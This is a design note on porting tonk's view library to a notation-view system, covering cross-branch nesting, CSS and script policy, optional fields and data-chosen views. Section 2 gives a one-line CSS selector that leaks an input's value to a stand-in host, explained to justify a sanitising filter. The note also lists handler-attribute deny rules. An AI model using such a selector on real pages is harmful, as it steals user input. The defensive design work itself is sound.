# Tonk constructs in notation views

**Phase: Directing.** Each construct below has its problem, at least
two approaches and a recommendation. Nothing in this note is decided:
each section ends with what is left for the maintainer.

## Problem

Tonk's library is to be ported by hand to notation views. Its 79
library views (85 facet templates, tonk main `7748919`) use eight
constructs that a notation view cannot say, or that `dialog-html`'s
policy refuses. A ported view that needs one of them cannot be written.
Stored tonk-display templates are not translated: the maintainer, via the
coordinator, 2026-12-02: "We can keep old view system in place, we don't
have to migrate automatically". So a space holds both kinds of view, and
the boundary between them needs a rule.

The principle at the top of [plan](plan.md) holds throughout. No
view-only mechanism where the general one can do the job; where the
general one cannot do it yet, the gap is named.

## The constructs, by how many library views each blocks

The counts are the tonk port worker's census of the 79 views
(2026-12-02), from extraction scripts checked by hand against the YAML.

| # | construct | views blocked | blocked today because | recommended notation form |
|---|---|---|---|---|
| 1 | nested display on another branch, `with="{branch}@{repo}"` | 17 | a view reads one branch | a mount element, [below](#1-a-nested-view-on-another-branch-17-views) |
| 2 | `<style>`, `<link rel=stylesheet>`, `<script>` | 12, 3, 3 (overlapping) | the policy refuses all three | a stylesheet as a record, attached by the renderer; scripts leave the view |
| 3 | `html:` forced attributes | 11 | nothing: `dialog-html` already sets every attribute with `setAttribute` | the plain attribute; data- booleans read as text |
| 4 | an absent optional field shown as a gap | 11 | built: `optional: true` and `(option …)` (§4) | - |
| 5 | model from data, `model={hole}` | 9 | a view is called by a name written in the view | the mount element, its view named by a value |
| 6 | state slots: loading, empty, no-entity, offline… | 7 | no state before a first frame; an empty level draws nothing | `data-state` on the mount root; empty by `unless` |
| 7 | a facet, `view=` | 7 | (static) nothing: a facet is another query | another query name; `view={view}` is #5 |
| 8 | `{dom.host/…}` 5, `with:src` 3 | 5, 3 | no host to read; `with:src` is #2 | a call's terms; #2 |

So **#1 and #5 are one mechanism** (a view mounted at an element, on a
branch, by a name from data), and it also serves #6's states and #8's
host terms. **#3 and #7 are not blocked.** **#4 is built**: the
notation declares optional fields (§4).

## 1. A nested view on another branch (17 views)

**The problem.** `tonk:space/route` (core.yaml:1993) is
`<tonk-display with="{branch}@{repo}" entity={replica} model=tonk/space />`:
the route view, on the site's branch, nests the space's view on the
space's branch. A notation view is a query on the branch its `Live` was
made for (`Live::new(branch)`), and nothing in a query names another
branch.

How tonk does it (fact, tonk-host/src/ops.rs:347-385, context.rs:23,
url.rs:35-42):
- tonk-display never reads `with`. Each subscription asks tonk-host for
  a route.
- The host reads the element's own `with` attribute, and the bridge's
  pinned one when it has none, then queries that branch's endpoint.
- A value still holding `{` means "no context yet". This works because
  a multi-part binding with an absent part leaves the attribute
  untouched (template.rs:404-418).

| Decision: how a view shows a view of another branch, for the problem above | | | |
|---|---|---|---|
| criterion \ approach | **A. A query reads another branch**: a premise names the branch, `(space ?s … at: ?branch)`, and the engine reads it | **B. A mount element**: the view writes `[:dialog-view {:branch ?b :repo ?r :view "tonk/space" :entity ?e}]`, and the renderer opens a `Live` on that branch and mounts its frames under the element | **C. A view per branch, composed by the page**: the page, not the view, decides which branch each region shows |
| serves the 17 views | 🟢 every one, and a query could also join across branches | every one: 9 are `<tonk-display with=…>`; the 10 on other elements become a mount element around them, or their element reads the branch itself | 🔴 the 16 whose branch comes from data cannot be fixed by the page |
| general or view-only | 🟢 general: any query may read another branch | 🟡 a renderer mechanism: each frame stays a query's answer, but the composition of two answers is the page's | 🟡 a page mechanism |
| engine cost | 🔴 a query over two branches: two replicas' indexes, subscriptions on both, a branch that may not be local, authorization per branch; none exists | none: two subscriptions, each on one branch | none |
| notation and lowering | 🔴 a premise term for the branch, a plan whose levels come from two replicas | none: the element is ordinary markup, its attributes ordinary holes | none |
| dialog-html and policy | none | a host that runs a nested mount under an element whose children the outer mount never writes (the template gives it none); the policy takes `dialog-view` as it takes any custom element | none |
| absent branch | ? a premise on an absent branch reads no rows | an absent `?b` leaves the attribute out (a lone variable), and the renderer mounts nothing until both are there: no `{` placeholder needed, the frame alone says it | - |

**A is out (the maintainer, via the coordinator, 2026-12-02):** "Query on
another branch can be left out. We don't really use it & when needed we
could use layers." So A is not a gap to close. If reading another
branch is ever needed, the route is dialog's layers, not a new premise
term.

**Recommendation (opinion, this worker):** B, which needs no engine work,
keeps each frame a function of one branch's state, and is the same
element #5 and #6 need.

**Where the 17 stand (fact, tonk worker, tonk main `7748919`, by each
template's open-element stack):**
- **(a) App chrome that picks the branch for a whole page: 15.** The five
  routes, the workspace shell, the two notebook routes, the inspector
  route, the tasks and version-control consoles, `tonk:space/chrome`,
  and four views whose only `with` is the profile branch for the bar
  (`tonk:hub`, `join/route`, `seed/route`, `not-found`). Several write
  one value on many elements (the version-control console six times),
  because tonk's cascade reaches only a display's own descendants.
- **(b) A list whose rows each sit on a different branch: 0.** The
  nearest, the hub's space list (`space`, directory, profile.yaml:359),
  takes each card's name from the profile's own mirror, not from the
  space's branch.
- **(c) Other: 2.**
  - `tonk:blob` hands its host's `with` to `<tonk-blob-media>`, whose
    script builds a blob URL from it.
  - `space` (directory) puts the literal `main@profile:tonk` on its list
    container, once.

So the maintainer's "we don't really use it" holds for queries, and the
mount element as it stands serves all 17: every one is once per page,
none per row.

**Translation.** Not trivial. A `with` value of the form `{a}@{b}`
becomes two attributes, and a literal `main@profile:tonk`
(profile.yaml:998) becomes two constants.

**Behaviour that changes.** All 16 hole-built `with` values rely on
tonk's "untouched" rule to keep `{…}` while a part is absent. In
`dialog-html`, a part absent from a multi-part attribute is written
empty, so `"{branch}@{repo}"` with no repo would read `main@`. The
coordinator (2026-12-02) decided to keep "empty": it is a function of the
frame alone. B does not hit this, because branch and repo are separate
lone variables, and a lone variable that is absent leaves its attribute
out.

**Found building B's prototype:** a template refuses an attribute named
`view`. It reads it as a view nested by reference: "a view nested by
reference is a query collected". So the mount element names its view
with `name`: `[:dialog-view {:name "note/card" …}]`.

**For the maintainer:**
- A or B.
- If B, whether the element is `dialog-view` or the embedder's own name.
- Whether `with` should cascade to nested mounts, as tonk's
  `forward_with` does, or each mount names its branch. Recommended: each
  names its own, since a cascade makes a node's meaning depend on where
  it stands.

## 2. Style, stylesheet links and script (12, 3 and 3 views)

**The problem.**
- `tonk:member` (core.yaml:881) holds a `<style>` styling `.roster > tonk-display`.
- `tonk:hub` (profile.yaml:3593) holds three `<link rel="stylesheet" with:src="look@space">`.
- Three views hold `<script type="tonk/module">` inside `<tonk-component>`. Each defines a custom element: `tonk-agent-invite-controls`, `tonk-agent-prompt`, `tonk-blob-media`.

The Html policy refuses `style`, `link` and `script` (`SCRIPTED` in
`rust/dialog-html/src/policy.rs`). The style is not scoped: there is no
shadow DOM (element.rs:549, view.rs:80). Rules are scoped by a wrapper
class or a tag, and some are global on purpose (`:root{--page…}`,
`body:has(…)`) (fact, census).

**Why the policy refuses.** A view is synced from peers. CSS from a peer
can do two things:
- read the page: `input[value^="a"]{background:url(//x/?a)}` exfiltrates a value one character at a time;
- cover it: an overlay over another view's buttons.

So style that crosses replicas is not as safe as text (fact: a known
attack class). Script is code from a peer.

| Decision: where a view's CSS lives, for the problem above | | | |
|---|---|---|---|
| criterion \ approach | **A. Inline `[:style "…"]`, constant text only** | **B. A stylesheet is a record**: `(stylesheet :hub text: "…")`, stored and synced like any fact; a view names the sheets it uses, `(view ?x [:section …] styles: [:look :hub])` or a premise; the renderer attaches each | **C. Page-owned CSS**: the library's CSS ships with the app bundle; views carry classes only |
| serves the 12 + 3 | 🟢 every inline sheet; the links become inline | 🟢 every one; `with:src="look@space"` is a name and an entity, as `link` is in tonk | 🟢 every one |
| general or view-only | 🟡 CSS inside markup is a view-only text | 🟢 a sheet is an ordinary record, read by an ordinary query, and one sheet serves many views, as tonk's `style:` dictionary does | 🟢 no mechanism |
| scope | 🟡 global, as tonk's | the renderer can scope each sheet to the mount's root (`@scope (root) { … }`), and refuse `:root` and `body` rules, or let the page opt a sheet in to global | page's choice |
| peer CSS risk | 🔴 a synced view carries CSS the page never vetted | 🟡 the same CSS, but in one place the renderer can filter: refuse `url()` outside the page's origin, `@import` and `position: fixed` | 🟢 none: only the app's own CSS |
| tonk's two cross-view sheets (`tonk:member` styling `.roster > tonk-display`; `space/chrome` styling `tonk-view:has(…)`) | work | 🟡 need the sheet unscoped, or the rule moved to the view it styles | work |
| user-made views (not the library) style themselves | yes | yes | 🔴 no |

**Recommendation (opinion):** B, scoped to the mount root, with `url()`
limited to the page's origin.
- A sheet is data, which the principle wants.
- The renderer is the one place where peer CSS can be filtered.
- Scoping fixes the leaks tonk lives with by convention.

**Today tonk ships peer CSS unfiltered** (fact: `<style>` sits in the
light DOM of the page rendering the view, census §2). So B without a
filter is parity with tonk, and B with `@scope` is already better.

**How B's filter would be done.** Not by matching the text. The renderer
lets the page's own CSS parser read the sheet, and walks what it built:

1. **Parse.** `new CSSStyleSheet()` and `replaceSync(text)`. A
   constructed sheet never loads `@import`: the parser drops it.
2. **Walk** `cssRules` through the CSSOM, recursing into grouping
   rules:
   - Keep `CSSStyleRule`, `CSSMediaRule`, `CSSSupportsRule`,
     `CSSKeyframesRule` and `CSSLayerBlockRule`.
   - Drop every other rule: `@import`, `@namespace`, `@font-face`
     (a font with a `src` comes from the page's own CSS), `@page` and
     anything the walk does not know.
3. **Per declaration** of a kept rule, read the parsed value from
   `CSSStyleDeclaration`, never the author's text. Drop the declaration
   when:
   - its value holds `url(`, `image-set(` or `src(` in the browser's
     serialization, which writes every URL as `url("…")`; or
   - it is `position: fixed`, which escapes the mount's box to cover
     other views; or
   - it is a custom property (`--x`) whose value holds a function or an
     escape. A custom property's value is kept as authored tokens and
     re-read where `var()` substitutes it, so `--x: u\72 l(…)` would
     become a URL there.
4. **Scope.** Make a second sheet holding only
   `@scope ([data-dialog-view="<id>"]) {}`, and `insertRule` each kept
   rule's `cssText` into that `CSSScopeRule`. `insertRule` parses exactly
   one rule and throws on more, so a sheet's text cannot close the
   scope's brace and escape it.
5. **Attach** the scoped sheet with `adoptedStyleSheets`.

What it refuses, in short: loading anything, a URL of any origin
(fonts and images come from the page's CSS), covering the page, and
styling outside the mount.

Its size is a hypothesis: about 100 lines of `web_sys` in
`dialog-html`'s browser host, plus a browser test per refusal.
Confirmed or refuted by building it. On a page without `@scope` (Firefox
before 128) the sheet is not attached: refused, not unscoped.

**Script is gone (recommendation):**
- All three scripts define custom elements, and a custom element is the
  page's (the policy's rule for any custom element).
- They move into the app bundle.
- A view never carries code.

**Fonts:** the one `@font-face` (profile.yaml:402) is in a sheet, so it
goes where the sheet goes; its relative `url()` is same-origin.

**For the maintainer:**
- B or C, or C for 0.6 with B after.
- Whether a sheet may be global by opt-in.
- What the renderer filters.

## 3. `html:` forced attributes (11 views)

**Not blocked.**
- `html:` exists so that tonk-display calls `setAttribute` instead of
  assigning a property (template.rs:288-313, 464), so
  `attributeChangedCallback` fires and `form=` is honoured.
- `dialog-html` always calls `setAttribute`. It sets a property only for
  `value`, `checked` and `selected`, and only on top of the attribute
  (`rust/dialog-html/src/browser.rs`, `live`).
- So `html:content={content}` is `:content ?content`.

**Translation:** drop the prefix (trivial).

**Behaviour that changes (fact, tonk worker, tonk main `7748919`):**
- **A boolean in a `data-` attribute.** Tonk's forced write removes the
  attribute when false (template.rs:420-423). `dialog-html` writes
  `"false"`: the maintainer's decision (via the coordinator,
  2026-12-02), because `aria-pressed="false"` is a toggle that is off.
  - Two of the 11 bind a boolean: `html:data-pinned={pinned}`
    (profile.yaml:1010) and `html:data-active={active}`
    (profile.yaml:2051).
  - Four readers test presence and must change when ported:
    - profile.yaml:503 and :505, CSS on `[data-active]`;
    - profile.yaml:2700 and :2770, `hasAttribute('data-pinned')`.
  - No CSS tests `[data-pinned]` or `[data-opened]`.
- **Tonk's rule 3.** Without `html:`, tonk assigns a lone non-text value
  as a JS property, never an attribute. Two views do so, and both are
  bugs in tonk today that `dialog-html`'s real attributes fix:
  - `space` (profile.yaml:1036) gives `<space-remove>` the number
    `data-space-founded`, which its script reads through `dataset`
    (:6646) and never sees. So a local-only space is never offered
    "delete-local".
  - `tonk:profile/row` (profile.yaml:2056) gives a `<button>` the boolean
    `data-active`, read as `dataset.active === 'true'` (:7973), which is
    never true.

  No view passes a list or a map this way.

## 4. An absent optional field shown as a gap (11 views)

**The problem.**
- `space` (profile.yaml:1018) shows `{name}`, and `name` is optional.
- The version-control console renders with no `entity`.
- Tonk keeps the row by planning optional scalars as substitutions
  (template.rs:162, resolve.rs:285).

When this was written, every field a view read was required, so a
missing one dropped the row: the notation declared no optional field.
It does now (below).

**What is already there (fact):**
- The engine has optional attributes (`AttributeDescriptor::is_optional`,
  `rust/dialog-query/src/concept/descriptor.rs`).
- Binding one to a variable reads "present or absent" (CHANGELOG, #932).
- The view path carries absence through to the page:
  - a hole is `Option<Value>` (`view::mount::Holes`);
  - the lowering's `one()` gives `None` for no value;
  - `dialog-html` draws `None` as empty text and leaves out a lone
    variable's attribute (`local`, `shown`).

| Decision: how a view shows an absent optional field | | |
|---|---|---|
| criterion \ approach | **A. Optional fields in the notation's concepts**, read by a view as any query reads them; absence reaches the hole | **B. A view-level default**, `(or ?name "")` in the template |
| general | 🟢 the general mechanism, being landed for queries anyway | 🔴 view-only |
| work in the view path | ? a hypothesis: none. The lowering's `Distinct` of an absent field gives an empty list and `one()` gives `None`. Confirmed by a view test over an optional field once it exists; refuted if the level query drops the row | template syntax and a policy rule |
| shows a gap | yes: empty text, attribute left out | yes |

**Recommendation:** A. Nothing view-specific.

**Built (A).** A concept's line declares a field `optional: true`, and a
view reads it `(option ?x)` (`tests/optional.rs`); the row stays where
the field is absent. The maintainer decided on 2026-12-03 that the
element mentioning an absent field is left out whole, none or once as a
`:many` field repeats (`design/macros/gaps.md` rows 8 and 63). As built
on the shape path, a written repeat does that, `(... [:span ?r])`
(`dialog-html/tests/html.rs`, `it_draws_an_absent_optional_field_as_nothing`),
and so does an element that mentions an `(option …)` read outside a
repeat: it is left out where the field is absent, never drawn empty
(`tests/views.rs`, `it_expands_and_resolves_a_view_with_an_optional_element`).
Only that element is left out: a handler of the row that sends the
field sends the command without it, and a row whose own element shows
the field is that element (`tests/optional.rs`).

## 5. A view chosen by data (9 views)

**The problem.** `tonk:site` (core.yaml:1808) is
`<tonk-display entity={this} model={concept} />`: the site renders
whichever route concept matched, named in a row. A notation view calls
another by the query name written in its template. Today a name in a
row is used only by a renderer playing the part, in the paged spike
(`design/macros/paged-views-spike.md`, finding 5).

| Decision: how a view shows a view whose name is data | | | |
|---|---|---|---|
| criterion \ approach | **A. A call by a variable name**: `(?view ?e is: ?x)` in a view's premises | **B. A family of queries told apart by a head constant**: one query per concept, `(query (site/route ?s concept: :notebook is: ?x) …)`, and a call that leaves the constant a variable, `(site/route ?s concept: ?c is: ?x)` | **C. The mount element of #1**, `:view ?name` from the row |
| general | 🟢 a higher-order call, general | 🟡 the family `display:` is written as; the open call is the one question taken back to the maintainer ([below](#b-restated-a-family-of-distinct-queries)) | 🟡 the renderer's |
| cost | 🔴 the plan lays out a template per call; a call whose template is chosen per row lays out every candidate, or lays out at run time | 🟡 the plan lays out each member's template, and each row takes the one its constant names. Today a view call that leaves the constant open is refused (`tests/display.rs`) | 🟢 none past #1 |
| open set (a user's own concept) | 🟢 | 🔴 only the definitions written | 🟢 |

**Recommendation (opinion):** C for 0.6: it is #1's element, with a name
from a row. B is the general mechanism for a closed set, and is worth
building after, since `display:` needs the same per-row choice.

**What C costs per row.** A mount element is a subscription of its own,
which is the nesting the notation views were built to avoid.
- **One per page:** C costs one subscription per element.
- **One per row of a list of N:** C costs N standing queries, each
  holding the engine's state for its levels, so N snapshots on the first
  frame and N to keep on every commit. The union form (B) is one
  subscription whose levels hold every row.
- So C is the right cost only where the data-chosen view stands once
  per page.

Where the nine stand (fact, tonk worker, tonk main `7748919`). Tonk pays
about 3-4 live subscriptions per nested display (element.rs:1365,
1373-1381, 1508-1512).
- **Once per page (5):**
  - `tonk:site` (core.yaml:1808), and its identical second declaration
    (profile.yaml:1732);
  - `directory/route` (core.yaml:2077);
  - `artifact/route` (core.yaml:2106);
  - `adhoc/route` (core.yaml:2140), which also takes `view={view}` from
    data.
- **Per row (4):**
  - `tonk:_` (core.yaml:42): the generic directory fallback, one per
    entity of any model, so unbounded;
  - `tonk:member` (core.yaml:881): one per member of a space, a handful;
  - `prose` (prose-editor.yaml:177): one per prose document, few;
  - `table` (table.yaml:543): one per workbook, few.

**Recommendation (decided by the coordinator, 2026-12-02):** the mount
element only where the view stands once per page; the family of queries
told apart by a head constant (B, restated below) where it stands per
row, pending the maintainer's answer on the open call. So the five routes take the mount
element, and the four lists take B. `tonk:_`, unbounded, is the one that
B must serve first.

### B restated: a family of distinct queries

**The maintainer, 2026-12-02 (via the coordinator):** a query does not
have several bodies. Queries told apart by a head constant, as
`display: :ui` and `display: :tui` are, are different queries. Two view
definitions of one query side by side make no sense ("which one even
gets rendered?").

So B is restated in his terms:
- **The family.** Each member is a query of its own, named by its name
  and its constant: `site/route` at `concept: :notebook`, `site/route`
  at `concept: :sheet`. Each is one body and one template, and none is
  a union of the others.
- **The open call.** `(site/route ?s concept: ?c is: ?x)` leaves the
  constant a variable. For each row, `?c` is one value, and the call
  means the member whose constant is that value. Exactly one member
  answers a row, so "which one gets rendered" has an answer per row:
  the one the row's data names.

**Is the call expressible today?** Over data, yes: a call of a query
whose definitions differ by a head constant, with the constant left
open, answers from each of them (the union the maintainer does not want
for views). Over views, no: the plan refuses a call that leaves the
constant open as ambiguous
(`it_refuses_an_ask_that_leaves_the_display_open`, `tests/display.rs`).
The notation also still stores the members as definitions of one query,
which is the form the maintainer rejects. Restating them as distinct
queries changes how they are stored, not what any one of them answers.

**What it costs.**
- **In the plan:** a place whose markup is one of K templates, chosen
  per row by the row's constant. The plan lays out all K and the row
  picks one.
- **In the mount:** a row whose constant changes is a removal and an
  insert with other markup, not a set.
- **In the engine:** one level subscription per member: K for the
  family, not one per row as C costs. For `tonk:_` (unbounded rows,
  bounded concepts) that is the difference that matters.
- **Open set:** still none past the members written. A user's own
  concept needs a member of its own.

**The question taken back to the maintainer:** is a call that leaves a
family's constant a variable a call of the family, one member per row?
Or should a view name its member, so that a data-chosen view always
goes through the mount element (C)? If the latter, the four per-row
uses pay C's cost per row, and `tonk:_` pays it unbounded.

**Not ported:** the `?field=v` filters. Tonk parses them but never
applies them (element.rs:1442, `phase2_query` has no caller) (fact, tonk
worker), and no library view uses one.

## 6. States: loading, empty, no-entity, offline (7 views)

**The problem.** `tonk:hub` (profile.yaml:3723) gives a nested display
three children:
- `slot="loading"` (skeleton rows);
- `slot="empty"` ("No spaces yet.");
- `slot="offline"` (a retry button).

tonk-display shows the one matching its `data-state` (state.rs:172,
621). `space/chrome` silences every state with empty slots.

Two kinds of state are braided together here:
- **Data**: empty, and no-entity. These are answers to a query: the
  level has no rows, or the entity has no facts.
- **The renderer's**: loading, offline, unauthorized. They describe the
  subscription, not the data, and no query can answer them.

| Decision: what a view shows in each state | | |
|---|---|---|
| criterion \ approach | **A. Slots on the mount element**, as tonk: `[:dialog-view {…} [:ul {:slot "loading"} …]]`; the host shows the slot matching its state | **B. Data states in the query, renderer states as an attribute**: "empty" is a second definition of the view with `(unless …)`; the host sets `data-state` on the mount root, and the page's CSS shows what it wants |
| general | 🟡 a slot vocabulary the host interprets | 🟢 empty is a query's answer; the renderer's state is the renderer's |
| notation | children of the mount element: the outer view's markup | 🟡 hypothesis: a view's union definitions with `unless` lay out. Confirmed by a view test; refuted if the plan refuses one |
| shows a skeleton while loading | 🟢 the slot | 🟡 by CSS on `[data-state=loading]` over children the outer view drew |

**Recommendation (opinion):** A for the renderer's states, since they
need content and only the host knows them. B for "empty", which is data
and becomes a query.

## 7. A facet: `view=` (7 views, 26 define one)

**Not blocked for the static case.**
- `view="name"` with `model="tonk:space"` asks for a second rendering of
  one concept.
- In the notation that is a second query: `(space/name ?s is: ?x)`.
- The facets in use (label, title, vc-row, directory, …) are all HTML, so
  they are not `display:`, which names a renderer and keys its policy.

**Translation:** trivial, a facet key becomes a query name.

The one dynamic facet, `view={view}` (core.yaml:2140), is #5.

**For the maintainer:** a facet as a query name, or as a head constant
(`facet: :label`), the union mechanism of #5 B. The query name is enough
until a facet is chosen by data.

## 8. `{dom.host/…}` and `with:src` (5 and 3 views)

`{dom.host/model}` reads an attribute of the element hosting the view
(element.rs:3493). In the notation, a called view takes its values from
its call's terms. So `model={dom.host/model}` is a term of the call, or
for a mount element (#1), one of its attributes.

**Translation:** trivial within a ported library.

`with={dom.host/with}` is #1's cascade; `with:src` is #2.

## The boundary between the two systems

A space holds tonk-display templates and notation views together.

**Proposed: one direction, old page chrome hosting notation views.**
- An old template writes `<dialog-view view="space/hub" entity="{this}"
  branch="{branch}" repo="{repo}">` with no children.
- `dialog-view` is a custom element the app bundle defines. On connect,
  it makes a `BrowserHost` on itself and mounts the view's frames, its
  branch's `Live` running where the app keeps it, a worker through
  `WireHost`.
- **Who owns the subtree:** the notation mount owns everything under
  `dialog-view`. tonk-display writes the element and its attributes and
  never its children: the template gives it none. If tonk-display
  re-renders the chrome and drops the element, its disconnect disposes
  the mount. A new element starts from a snapshot. `HtmlError::Detached`
  is the signal if anything else takes its nodes.
- **Policy:**
  - The notation view was checked under the Html policy where it was
    defined, and nothing it draws escapes `dialog-view`.
  - The old template around it is unchecked, as it is today.
  - The policy does not cross the boundary in either direction.
- **Context:** `dialog-view` takes its branch from its own attributes. To
  get tonk's cascade, add it to `ROUTING_CONSUMERS` (element.rs:3208),
  a one-line change on tonk's side.

**Refused: a notation view nesting a tonk-display.**
- A notation view that writes `[:tonk-display {:model ?m}]` would hand a
  row's value to an unchecked renderer as its model.
- The Html policy takes any custom element, so `dialog-html` does not
  refuse it today.
- Tonk refuses it: the policy is the embedder's to register
  (`Analyzer::with_policies`). So tonk registers, for `ui`, a policy that
  is `Html` and also refuses `tonk-*` elements.
- No change in `dialog-html`.

**For the maintainer:**
- Whether one direction is enough for 0.6.
- The element's name.

## The handler rule and `data-on…` (from the policy)

**The fact, before the narrower rule below:** `named`
(`rust/dialog-html/src/policy.rs`) refused an attribute when any hyphen
segment of its name started with `on`. That refused `onclick`, and also
`data-online`, `data-one` and `data-only`, which are data.

**What the rule must keep refusing (fact):**
- `data-on-click`: Datastar's event handler syntax. Its value runs.
- `data-hx-on`: htmx 1.9's handler attribute, which htmx reads with or
  without `data-`.

So "a `data-on` name is data" is not true in general. The coordinator's
premise holds for `data-online`, not for `data-on-…`.

**The narrower rule, built (2026-12-02, approved by the coordinator):**
- Refuse a name whose first segment starts with `on`: `onclick`, `on`.
- Refuse any later segment that is exactly `on`: `data-on-click`,
  `data-hx-on`, `aria-on`.
- Take a later segment that merely starts with `on`: `data-online`,
  `data-one`, `data-only`.

The colon and double-hyphen forms (`hx-on:click`, `data-hx-on--click`)
are refused already by the name's shape. Pinned by
`it_refuses_a_handler_segment_but_takes_a_word_starting_on`
(`rust/dialog-html/src/policy.rs`).

**The larger hole: a page that loads such a library.** Refusing names is
not the boundary against a library that reads attributes as code:
- Datastar evaluates `data-text`, `data-show`, `data-bind`,
  `data-signals`, `data-effect` and `data-computed`;
- htmx makes requests with the person's credentials from
  `hx-get`/`hx-post`, also as `data-hx-get`;
- Alpine evaluates `x-data` and `x-init`, also as `data-x-data`.

The policy refuses the unprefixed forms by their shape. It takes every
`data-` form but `data-…-on-…`, because views write data there. The
crate's doc now states the assumption: a page that mounts views loads no
such library, or its embedder's `ui` policy wraps `Html` and refuses that
library's prefixes.

**No tonk page loads one** (fact, tonk worker, 2026-12-02). They searched
the repository for htmx, Datastar, Alpine, Knockout, petite-vue, Vue,
Stimulus, hyperscript and Unpoly, read package.json, and read
`rust/tonk-ui/index.html`'s scripts (fabb.js, posthog, the Web Awesome
loader). None was found. Web Awesome is Lit, with typed converters and no
`eval`. The only attribute run as code is the page's own `onload` on its
stylesheet links.

**The library's names (fact):** one name has a segment starting with
`on`: `data-signed-out-only` (`tonk:space/chrome`, profile.yaml:4616-4665,
tested by CSS at :4489). The narrower rule takes it; the old one refused
it. No library view uses `data-on…` or an `onclick`-style attribute.

## Claims

| claim | kind | backing | status |
|---|---|---|---|
| the eight constructs and their counts | fact | tonk port worker's census, tonk main `7748919`, 2026-12-02 | holds |
| tonk resolves `with` per element, with no ancestor walk; the cascade is `forward_with` | fact | tonk-host/src/context.rs:23, tonk-display/src/element.rs:3170 | holds |
| `dialog-html` sets every attribute with `setAttribute` | fact | `rust/dialog-html/src/browser.rs` | holds |
| a hole's absence reaches the page as empty text or a left-out attribute | fact | `view::mount::Holes`, `dialog_html::local` | holds |
| a view over an optional field keeps its row | confirmed | `tests/views.rs`, `it_expands_and_resolves_a_view_with_an_optional_element` | closed |
| a view's union definitions with `unless` lay out | hypothesis | a view test; refuted if the plan refuses one | open |
| CSS synced from a peer can read and cover the page | fact | the attribute-selector exfiltration and overlay classes | holds |
| B (mount element) is the smallest form for #1, #5 and #6 together | opinion | this worker, 2026-12-02; for #5 only where once per page (coordinator) | - |
| a query on another branch is not needed; layers would serve | opinion | the maintainer, 2026-12-02 | decides A out |
| per-mount branch over cascade | opinion | this worker, 2026-12-02 | - |
| which `html:` fields are booleans tested by presence | fact | two booleans, four presence readers (tonk worker, 2026-12-02) | holds |
| no tonk page loads a library that reads attributes as code | fact | tonk worker's search, tonk main `7748919`, 2026-12-02 | holds |
| each of the nine data-chosen displays stands once per page | hypothesis | tonk worker, 2026-12-02: five once per page, four per row | refuted |
| the CSSOM filter is about 100 lines | hypothesis | building it | open |
| how many views hand a typed property without `html:` | fact | two, both bugs in tonk today (tonk worker, 2026-12-02) | holds |
